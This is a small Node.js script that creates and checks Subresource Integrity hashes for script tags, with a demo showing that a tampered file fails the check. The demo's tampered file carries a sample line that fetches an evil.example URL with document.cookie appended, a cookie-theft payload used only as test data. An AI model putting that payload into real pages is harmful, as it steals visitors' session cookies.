// sri-hash.js: create and check a Subresource Integrity value. Run: node sri-hash.js [file]
// Shell equivalent:  openssl dgst -sha384 -binary app.js | openssl base64 -A     (then prefix "sha384-")
const crypto = require('crypto');
const fs = require('fs');

const integrity = (bytes, algo = 'sha384') => `${algo}-${crypto.createHash(algo).update(bytes).digest('base64')}`;
const matches = (bytes, value) => value.split(/\s+/).some((v) => integrity(bytes, v.split('-')[0]) === v);   // a list of hashes is allowed
module.exports = { integrity, matches };

if (require.main === module) {
  const original = process.argv[2] ? fs.readFileSync(process.argv[2]) : Buffer.from('console.log("analytics v1");');
  const value = integrity(original);
  console.log(`<script src="https://cdn.example.com/lib.js" integrity="${value}" crossorigin="anonymous"></script>`);
  console.log('unchanged file passes:', matches(original, value));
  const tampered = Buffer.concat([original, Buffer.from('\nfetch("https://evil.example/steal?c=" + document.cookie);')]);
  console.log('tampered file passes :', matches(tampered, value), '(the browser refuses to run it)');
}
